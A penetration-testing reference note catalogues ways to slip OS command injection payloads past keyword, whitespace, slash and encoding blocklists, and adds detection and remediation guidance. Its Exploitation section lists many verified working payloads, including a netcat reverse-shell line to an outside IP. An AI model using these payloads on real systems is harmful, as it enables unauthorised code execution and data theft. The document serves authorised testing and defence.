# Command Injection Filter Bypass

When the separator works but the command does not, the target is running a blocklist — and this note is the catalogue of quoting, expansion, globbing, encoding and whitespace tricks that get the same bytes past it and into the same shell.

> [!warning] Authorized use only
> Everything here is written to defeat a security control on somebody else's server. Bypassing a filter is unauthorised access unless you have written permission covering exactly that target. Test only systems you own or are explicitly contracted to test, keep payloads non-destructive, and record every bypass you find so the client can fix it.

---

## Overview

A blocklist inspects a string. A shell executes a *different* string — the one that exists after quote removal, parameter expansion, command substitution and pathname expansion have all run. Every technique below exploits that gap:

```bash
# What the filter sees:  c""at${IFS}/etc/passwd    (no "cat", no space)
# What the shell runs:   cat /etc/passwd
$ bash -c 'c""at${IFS}/tmp/pw.txt'
root:x:0:0
```

Filters in the wild block one or more of four things, and the four groups of techniques map onto them one-for-one:

| What is blocked | What defeats it |
|---|---|
| Command names (`cat`, `id`, `wget`, `nc`) | Quoting, backslashes, empty variables, globs, string reconstruction. |
| Whitespace | `${IFS}`, `%09`, brace expansion, `<` redirection, `$IFS$9`. |
| Slashes and path characters | `${PATH:0:1}`, `${PATH%%u*}`, `cd` first, globs. |
| Specific byte values | URL encoding, double encoding, base64, hex, `rev`. |

If the separator itself is what is blocked, that is a different problem — see [[Command-Injection-Separators]] for the full operator set and the platform differences. If nothing is reflected at all, the filter may be fine and the output simply discarded; go to [[Blind-Command-Injection-Payloads]].

---

## How It Works

### Shell expansion order is the whole attack

POSIX specifies the order in which a shell processes a command line, and every step after tokenisation happens *after* any filter has already made its decision:

1. Tokenisation and quote recognition
2. Parameter expansion (`$VAR`, `${IFS}`, `${PATH:0:1}`), command substitution (`$( )`, `` ` ` ``) and arithmetic expansion
3. Field splitting on `IFS`
4. Pathname expansion (globbing: `*`, `?`, `[…]`)
5. Quote removal
6. Redirection
7. Execution

A blocklist matching the literal string `cat` runs before step 1. `c""at` contains no `cat` until quote removal at step 5. `${IFS}` contains no space until step 2. `/bin/c?t` contains no `cat` until step 4. The filter and the shell are simply looking at two different strings.

### `IFS` is a real variable with a real default

`IFS` — the Internal Field Separator — is what the shell splits words on. Its default value is space, tab, newline:

```bash
$ bash -c 'printf "%s" "$IFS" | xxd | head -1'
00000000: 2009 0a                                    ..
```

`0x20 0x09 0x0a`. Confirmed present even in a scrubbed environment:

```bash
$ env -i /bin/bash -c 'printf "[%s]" "$IFS" | xxd | head -1'
00000000: 5b20 090a 5d                              [ ..]
```

So `${IFS}` expands to a space-equivalent in every shell that has run its own initialisation — including `dash`, which is `/bin/sh` on Debian and Ubuntu:

```bash
$ dash -c 'cat${IFS}/tmp/pw.txt'
root:x:0:0
```

### Undefined variables expand to nothing

`$@` and `$*` are the positional-parameter arrays; with no arguments they expand to the empty string. `$9` is the ninth positional parameter, which in a `-c` invocation does not exist. `${anythingunset}` behaves the same. All four therefore split a keyword without changing what runs:

```bash
$ bash -c 'c$@at /tmp/pw.txt'
root:x:0:0
$ bash -c 'c$9at /tmp/pw.txt'
root:x:0:0
$ bash -c 'c${zzz}at /tmp/pw.txt'
root:x:0:0
$ dash -c 'c$*at /tmp/pw.txt'
root:x:0:0
```

This is the technique behind commix's `dollaratsigns.py` and `uninitializedvariable.py` tampers.

### Not everything is portable — check which shell you have

Several widely-repeated tricks are **bash-only** and fail on `dash`, which is what `system()` actually invokes on Debian-family systems. Tested here:

| Technique | bash 5.3 | dash |
|---|---|---|
| `${IFS}` | works | works |
| `$@` / `$*` / `$9` | works | works |
| `c""at`, `c'a't`, `\c\at` | works | works |
| `${PATH:0:1}` substring | works | **`Bad substitution`** |
| `{cat,/etc/passwd}` brace expansion | works | **`not found`** |
| `cat</etc/passwd` | works | works |
| `$(printf "\143\141\164")` | works | works |

```bash
$ dash -c 'echo ${PATH:0:1}'
dash: 1: Bad substitution
$ dash -c '{cat,/tmp/pw.txt}'
dash: 1: {cat,/tmp/pw.txt}: not found
```

A payload that dies with `Bad substitution` is telling you the target is `dash`, not that the filter caught you — that is useful information, not a failure. The POSIX-portable substitute for "first character of a variable" is a suffix-removal expansion:

```bash
$ dash -c 'echo ${HOME%%${HOME#?}}'
/
```

### Case folding is platform-dependent — and it is the trick most often stated wrongly

Unix command lookup is **case-sensitive**. `randomcase` does not produce a working command on Linux:

```bash
$ bash -c 'CaT /tmp/pw.txt'
bash: line 1: CaT: command not found
```

It is still useful, but only in two specific ways:

1. **Against a case-sensitive filter, combined with a case-folding shell.** Pipe the mixed-case string through `tr` and the shell runs the lowercase result: `$(tr "[A-Z]" "[a-z]" <<< "ID")` evaluates to `id`.
   ```bash
   $ bash -c 'echo $(tr "[A-Z]" "[a-z]" <<< "ID")'
   id
   ```
2. **On Windows.** `cmd.exe` command resolution *is* case-insensitive, so `WhOaMi`, `NeT UsEr` and `SySteMinFo` execute normally while defeating a case-sensitive signature. Likewise `^` is `cmd.exe`'s escape character, so `wh^oami` runs — but `c^at` is meaningless to `sh`:
   ```bash
   $ bash -c 'c^at /tmp/pw.txt'
   bash: line 1: c^at: command not found
   ```

That is the accurate split: **quote/backslash/variable splitting for Unix, caret and case folding for Windows.**

---

## Finding It

Fingerprint the filter before trying to beat it. Send single characters and single words and record which ones change the response, then classify:

```bash
# Character probes — one per request.
; | & ` $ ( ) { } < > * ? ' " \ / space tab %0a
```

```bash
# Keyword probes — appended after a separator you already know works.
id
cat
whoami
uname
curl
wget
nc
sleep
```

Four distinguishable outcomes, each pointing at a different bypass family:

| Response | Diagnosis | Go to |
|---|---|---|
| `403` with a vendor page, before the app runs | Network WAF | Encoding, chunking, header smuggling |
| Application error page listing "invalid characters" | App-side blocklist | Quoting, expansion, globs |
| Input silently stripped (echoed back shorter) | Sanitiser, not a rejecter | Doubling: `;;`, `|||`, `c;;at` |
| Empty result, `200`, normal size | Not a filter — no output channel | [[Blind-Command-Injection-Payloads]] |

The **stripping** case deserves its own note: a sanitiser that removes `cat` once from `ccatat` leaves `cat`. Same for separators — `;;id` survives a filter that deletes a single `;`. Always test the doubled form before concluding a keyword is blocked.

Fingerprint the shell too, because half the table above is bash-only:

```bash
; echo ${BASH_VERSION:-not-bash}
; echo $0
; readlink /bin/sh
```

---

## Exploitation

### Keyword splitting — quotes, backslashes, empty variables

The shell strips quotes and backslashes before execution, so all of these reach the same binary. Every form below was run and verified:

```bash
c""at /etc/passwd
c''at /etc/passwd
c'a't /etc/passwd
"c"a"t" /etc/passwd
\c\at /etc/passwd
c\at /etc/passwd
c$@at /etc/passwd
c$*at /etc/passwd
c$9at /etc/passwd
c${zzz}at /etc/passwd
wh$@oami
w\ho\ami
n""c -e /bin/sh 10.0.0.5 4444
```

Windows forms, using `cmd.exe`'s caret escape and its case-insensitivity:

```bat
wh^oami
w"h"o"a"mi
WhOaMi
ne^t user
ty^pe C:\Windows\win.ini
p^o^w^e^r^s^h^e^l^l -c whoami
```

### Whitespace substitutes

Filters that block the literal space character — or a WAF rule that keys on `cat /etc`, which needs the space — fall to any of these. All verified:

```bash
cat${IFS}/etc/passwd
cat$IFS/etc/passwd
cat${IFS}$9/etc/passwd
cat$IFS$9/etc/passwd
cat%09/etc/passwd
{cat,/etc/passwd}
cat</etc/passwd
X=$IFS;cat${X}/etc/passwd
```

`%09` is a horizontal tab, which is in the default `IFS`, so the shell splits on it exactly like a space:

```bash
$ bash -c $'cat\t/tmp/pw.txt'
root:x:0:0
```

`{cat,/etc/passwd}` is brace expansion, which produces two words with no whitespace character anywhere in the source — but it is **bash-only**, as the portability table above shows.

`cat</etc/passwd` uses redirection rather than an argument, which also defeats a filter that inspects command *arguments* specifically. It only works for commands that read stdin.

> [!note]
> commix's `space2ifs.py`, `space2htab.py`, `space2plus.py` and `space2vtab.py` tampers automate exactly this substitution. Be aware that vertical tab (`%0b`) is **not** in the default `IFS` and is not treated as a separator by bash — `space2vtab` relies on an intermediary decoding it into something else and is the least reliable of the four:
> ```bash
> $ bash -c $'cat\v/tmp/pw.txt'
> bash: line 1: cat/tmp/pw.txt: No such file or directory
> ```

### Wildcards and globbing

Pathname expansion happens after the filter and reconstructs a blocked command name from characters the filter permits:

```bash
/???/c?t /etc/passwd
/?in/?at /etc/passwd
/bin/[c]at /etc/passwd
/usr/bin/wh?ami
/???/??t /???/p??s??
/bin/c?t /e??/p??s??
```

There is a real caveat that most payload lists omit: **a glob expands to every match, and they all become arguments**. On this machine:

```bash
$ bash -c 'echo /bin/c?t'
/bin/cat /bin/cct /bin/cut /bin/cvt
```

`/bin/c?t /etc/passwd` therefore runs `/bin/cat /bin/cct /bin/cut /etc/passwd` — `cat` dumps three binaries before it reaches the file you wanted. Two fixes: use a **character class around a single letter**, which matches exactly one path, or add enough `?` to make the pattern unique.

```bash
$ bash -c '/bin/[c]at /tmp/pw.txt'
root:x:0:0
$ bash -c '/?in/?at /tmp/pw.txt'
root:x:0:0
$ bash -c '/usr/bin/wh?ami'
labuser
```

Glob-prefixed probe variants, for injection points that are already treated as a filename pattern:

```bash
test*; ls -lhtR /var/www/
test* || perl -e 'print "X"x16096'
test* | perl -e 'print "X"x16096'
test* & perl -e 'print "X"x16096'
test* && perl -e 'print "X"x16096'
test*; perl -e 'print "X"x16096'
```

### Slash substitutes

When `/` is filtered, rebuild it from an environment variable. `${PATH:0:1}` is the well-known bash form; `${PATH%%u*}` is the POSIX-portable one used by commix's `slash2env.py` tamper:

```bash
${PATH:0:1}etc${PATH:0:1}passwd
${HOME:0:1}etc${HOME:0:1}passwd
${PATH%%u*}etc${PATH%%u*}passwd
cat ${PATH:0:1}etc${PATH:0:1}passwd
```

```bash
$ env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin \
    /bin/bash -c 'echo "[${PATH%%u*}]"'
[/]
```

> [!warning] `${PATH%%u*}` is not universally `/`
> It strips everything from the first `u` onward. That yields `/` on a conventional `PATH` beginning `/usr/…`, but on a `PATH` whose first entry contains no `u` before the first directory it yields far more. Verify with `echo "[${PATH%%u*}]"` before you build a payload on it. `${PATH:0:1}` is exact, but bash-only.

The alternative to reconstructing slashes is not to need them: `cd etc; cat passwd` or `cd /;cd etc;cat passwd` reaches the same file with the slash appearing only where a filter may allow it.

### Encoding the whole payload

The strongest single technique when a filter blocks many characters: encode everything, and use only alphanumerics plus `=` in the payload body.

```bash
# base64 — the standard form
echo Y2F0IC9ldGMvcGFzc3dk | base64 -d | sh
echo "Y2F0IC9ldGMvcGFzc3dk" | base64 -d | bash
eval $(echo Y2F0IC9ldGMvcGFzc3dk | base64 -d)
```

Verified end to end:

```bash
$ echo -n 'cat /tmp/pw.txt' | base64
Y2F0IC90bXAvcHcudHh0
$ bash -c 'eval $(echo Y2F0IC90bXAvcHcudHh0|base64 -d)'
root:x:0:0
```

Octal and hex reconstruction, which need no external decoder and work in `dash`:

```bash
$(printf "\143\141\164") /etc/passwd
$(printf "\x63\x61\x74") /etc/passwd
$(echo -e "\x2f\x62\x69\x6e\x2f\x63\x61\x74") /etc/passwd
```

String reversal, which is what commix's `rev.py` produces:

```bash
$(rev<<<'tac') /etc/passwd
echo 'dwssap/cte/ tac' | rev | sh
```

```bash
$ bash -c 'echo "dwssap/cte/ tac" | rev | sh'
root:x:0:0:root:/root:/usr/bin/zsh
```

Transport-layer encoding, which targets the proxy rather than the shell:

- **URL-encode for transport.** `&` must be `%26` or it splits the parameter. `#` must be `%23`. `+` decodes to a space — use `%2B` for a literal plus. `;` is often safe raw but encode it as `%3B` if the front end mangles it.
- **Double URL-encoding** (`%252f` → `%2f` → `/`, `%253b` → `%3b` → `;`) defeats an inspecting proxy that decodes once before the application decodes again. Test `%2531` first: if the application echoes `1`, it is double-decoding and the whole payload can go through in that form.
- **Overlong and mixed encodings.** `%c0%af` for `/` is rejected by any correct UTF-8 decoder but is still accepted by some legacy stacks; try it, do not rely on it.
- **Change the body format.** A WAF rule written for `application/x-www-form-urlencoded` frequently does not fire on the same parameter sent as JSON, multipart, or as a `Content-Type: text/plain` body the framework still parses.

### Sinks that are not the shell

If the sink is `eval()` rather than `system()`, the filter is usually looking for shell metacharacters that are not needed at all, and the evasion moves one level up into the language. The same three ideas transfer directly:

- **Compute the constant instead of writing it.** PHP's `hexdec(dechex(20))` evaluates to `20` without the literal digits appearing beside the function name; `chr(99).chr(97).chr(116)` builds `cat` with no `cat` in the source. The `{${sleep(hexdec(dechex(20)))}}` payloads in [[Blind-Command-Injection-Payloads]] are exactly this.
- **Use an interpolation primitive rather than a bare call.** `${@print(...)}` runs inside a double-quoted string, so it lands in sinks where a plain function call is rejected. The full set lives in [[Command-Injection-Payload]].
- **Move the command into a header.** A filter on the query string does not inspect `User-Agent`; a sink that evaluates `$_SERVER['HTTP_USER_AGENT']` turns that header into the command channel.

For sink-by-sink treatment see [[PHP-Code-Injection]], [[Python-Code-Injection]] and [[Server-Side-JavaScript-Injection]].

### Automating with `commix`

`commix` v4.1 is installed on this machine and ships tamper scripts implementing most of the above. The list below is taken from `commix --list-tampers` on this host:

| Tamper | What it does |
|---|---|
| `backslashes.py` | Adds backslashes (`\`) between the characters in a given payload. |
| `backticks.py` | Uses backticks (`` ` ``) instead of `$()` for command substitution. |
| `base64encode.py` | Base64 all characters in a given payload. |
| `caret.py` | Adds caret symbol (`^`) between the characters — Windows. |
| `dollaratsigns.py` | Adds `$@` between the characters in a given payload. |
| `doublequotes.py` / `singlequotes.py` | Adds `"` / `'` between the characters in a given payload. |
| `hexencode.py` | Hex all characters in a given payload. |
| `multiplespaces.py` | Adds multiple spaces around OS commands. |
| `nested.py` | Adds double quotes around the whole payload. |
| `printf2echo.py` | Replaces the `printf`-based ASCII-to-decimal conversion with an `od`-based one. |
| `randomcase.py` | Replaces each character with a random case — Windows-effective only. |
| `rev.py` | Reverses (characterwise) the supplied OS commands. |
| `slash2env.py` | Replaces `/` with the environment-variable value `${PATH%%u*}`. |
| `sleep2timeout.py` / `sleep2usleep.py` | Replaces `sleep` with `timeout` / `usleep`. |
| `space2htab.py` | Replaces `%20` with horizontal tab (`%09`). |
| `space2ifs.py` | Replaces `%20` with `$IFS`. |
| `space2plus.py` | Replaces `%20` with `+`. |
| `space2vtab.py` | Replaces `%20` with vertical tab (`%0b`). |
| `uninitializedvariable.py` | Inserts randomly generated uninitialised bash variables between characters. |
| `xforwardedfor.py` | Appends a fake `X-Forwarded-For` header (and similar). |

```bash
# Stack tampers, skip WAF heuristics, and force the shell family.
commix -u 'http://target.lab/ping.php?host=127.0.0.1' -p host \
       --tamper=space2ifs,randomcase,base64encode \
       --skip-waf --os=Unix --batch
```

```bash
# Replay a saved request from mitmproxy with a tamper chain.
commix -r ping.req --level=3 --tamper=space2htab,dollaratsigns --os-cmd='id'
```

`sleep2timeout` and `sleep2usleep` matter for [[Blind-Command-Injection-Payloads]] when `sleep` itself is the blocked keyword; both `timeout` and `usleep` are present on this machine, and `timeout 5 sleep 10` returns after 5 seconds, giving the same measurable delay.

---

## Impact

| Aspect | Detail |
|---|---|
| What the bypass changes | Nothing about the underlying flaw — it converts an unexploitable-looking injection point into a confirmed remote code execution. |
| Reporting consequence | A finding downgraded to "informational — blocked by WAF" is wrong if any technique here works. Report the working bypass explicitly. |
| Defence invalidated | Every character and keyword blocklist, and every WAF rule expressed as a signature on the decoded parameter. |
| Confidentiality / Integrity / Availability | Identical to unfiltered command injection: full read and write as the application user, and trivial denial of service. |
| Detection cost to the defender | High — the bypassed payload frequently contains none of the strings the SOC alerts on, which is why process-tree telemetry matters more than request signatures. |
| CWE | [CWE-78](https://cwe.mitre.org/data/definitions/78.html) with [CWE-184](https://cwe.mitre.org/data/definitions/184.html) (Incomplete List of Disallowed Inputs) as the root cause of the failed control. |
| Severity | Critical. A bypassable blocklist provides no reduction in severity. |

---

## Detection

The whole point of these payloads is that the obvious strings are absent, so signature-based request inspection is the *weakest* control here. Rank detection accordingly:

- **Process-tree telemetry first.** `httpd`, `nginx`, `php-fpm`, `node` or `w3wp.exe` spawning `sh`, `bash`, `cmd.exe`, `powershell.exe`, `base64`, `rev`, `printf`, `tr`, `od`, `xargs`, `curl` or `nc`. Every technique above still ends in `execve()`, and no amount of encoding hides that from `auditd` or Sysmon Event ID 1. Alert on the parent, not the child name.
- **`base64 -d` piped into a shell.** The command line `base64 -d | sh` (or `| bash`) in an `execve` record from a web process is an attack, full stop. Same for `rev | sh` and `xargs sh`.
- **Evasion constructs are themselves signatures.** `${IFS}`, `$IFS$9`, `$@`, `$*`, `${PATH:0:1}`, `${PATH%%u*}`, `%09` inside a value that should be a hostname or an ID. These have zero legitimate use in user input, so a rule matching them has an extremely low false-positive rate — much lower than one matching `cat`.
- **Doubled metacharacters.** `;;`, `||||`, `ccatat`, `&&&&` indicate someone probing a stripping sanitiser rather than a rejecting one.
- **Double-encoded sequences.** `%25` followed by two hex digits in a parameter that the application will decode again. Log both the raw and the fully-decoded value and alert when they differ by more than one decode round.
- **Glob characters in non-path parameters.** `?` and `[` `]` in a hostname or numeric ID field, especially in the patterns `/???/`, `/?in/`, `[c]at`.
- **WAF block followed by a burst of near-identical requests.** A `403` immediately followed by twenty variants of the same parameter is the bypass search itself. Correlate on source IP plus endpoint plus parameter name and alert on the *sequence*, not the individual request.
- **Unexpected outbound connections and new files in the document root**, which are what the successful bypass is usually for — see [[Blind-Command-Injection-Payloads]] and [[Command-Injection-Payload]].

---

## Remediation

> [!important]
> The only correct remediation for this note is: **stop relying on the filter.** Everything above exists because character and keyword blocklists cannot be made complete. Do not respond to a bypass report by adding `${IFS}` to the blocklist.

1. **Remove the shell.** Use a language API instead of shelling out. Nothing on this page functions if there is no shell to expand it.
2. **Pass arguments as an array to an `execve`-family API** — `subprocess.run([...], shell=False)`, `child_process.execFile`, `ProcessBuilder(String...)`, `proc_open` with an array. Quote removal, parameter expansion and globbing all belong to the shell; skip the shell and none of them happen. `c""at` stays the literal seven-character string `c""at` and simply fails to be a valid filename.
3. **Validate positively.** Accept `^[A-Za-z0-9._-]{1,64}$` and reject everything else; or better, map the input to one of a fixed set of server-side values so the user's bytes never reach the command at all. An allowlist has no bypass table.
4. **Reject, do not strip.** If you must sanitise, fail the request. Silent removal creates the `ccatat` → `cat` class of bug, and it makes the flaw invisible in your own logs.
5. **Decode exactly once, at the edge, and validate after decoding.** Double-encoding bypasses exist because a proxy and an application disagree about how many decode rounds have happened. Normalise once, then hand the canonical value onward and reject anything containing a further `%`.
6. **Do not depend on a WAF as the control.** It is a useful detection and rate-limiting layer and a reasonable stop-gap while a fix ships; it is not the fix. Track WAF-only mitigations as open risk with a remediation date.
7. **Harden the runtime so a bypass yields little.** Read-only filesystem, no `curl`/`wget`/`nc`/`base64`/compilers in the image, unprivileged user, default-deny egress, and no write access to the document root. A distroless container removes most of the binaries every payload above depends on.
8. **Instrument `execve`.** Item 1 of Detection is the control that works when prevention fails, and it is unaffected by encoding.

---

## References

- The Open Group Base Specifications — Shell Command Language, word expansions and the order of expansion — <https://pubs.opengroup.org/onlinepubs/9799919799/utilities/V3_chap02.html>
- GNU Bash Reference Manual — Shell Expansions — <https://www.gnu.org/software/bash/manual/bash.html#Shell-Expansions>
- GNU Bash Reference Manual — Shell Parameter Expansion (`${var:offset:length}`, `${var%%pattern}`) — <https://www.gnu.org/software/bash/manual/bash.html#Shell-Parameter-Expansion>
- Microsoft Learn — `cmd` command reference, the `^` escape character — <https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cmd>
- commix project — tamper scripts — <https://github.com/commixproject/commix/tree/master/src/core/tamper>
- OWASP OS Command Injection Defense Cheat Sheet — <https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html>
- CWE-78 — Improper Neutralization of Special Elements used in an OS Command — <https://cwe.mitre.org/data/definitions/78.html>
- CWE-184 — Incomplete List of Disallowed Inputs — <https://cwe.mitre.org/data/definitions/184.html>
- GTFOBins — alternative binaries when the obvious one is blocked or absent — <https://gtfobins.github.io/>

---

## Related
- [[Command-Injection-Separators]] — the operator set to use once the command name is getting through.
- [[Blind-Command-Injection-Payloads]] — confirming a bypass worked when the response shows nothing.
- [[Command-Injection-Payload]] — the payload hub, and the enumeration and shell payloads to run after the bypass.
- [[OS-Command-Injection]] — the vulnerability, the PHP sinks, and the real limits of `escapeshellarg()`.
- [[OS-Command-Injection-Example]] — lab scripts whose regex and escaping defences these techniques are designed against.
- [[SQLi-WAF-Bypass-Payloads]] — the same filter-versus-parser gap against a SQL interpreter.
- [[Upload-Filter-Bypass]] — the same blocklist-completeness failure applied to file uploads.
- [[PHP-Code-Injection]] — evasion when the sink evaluates PHP rather than invoking a shell.
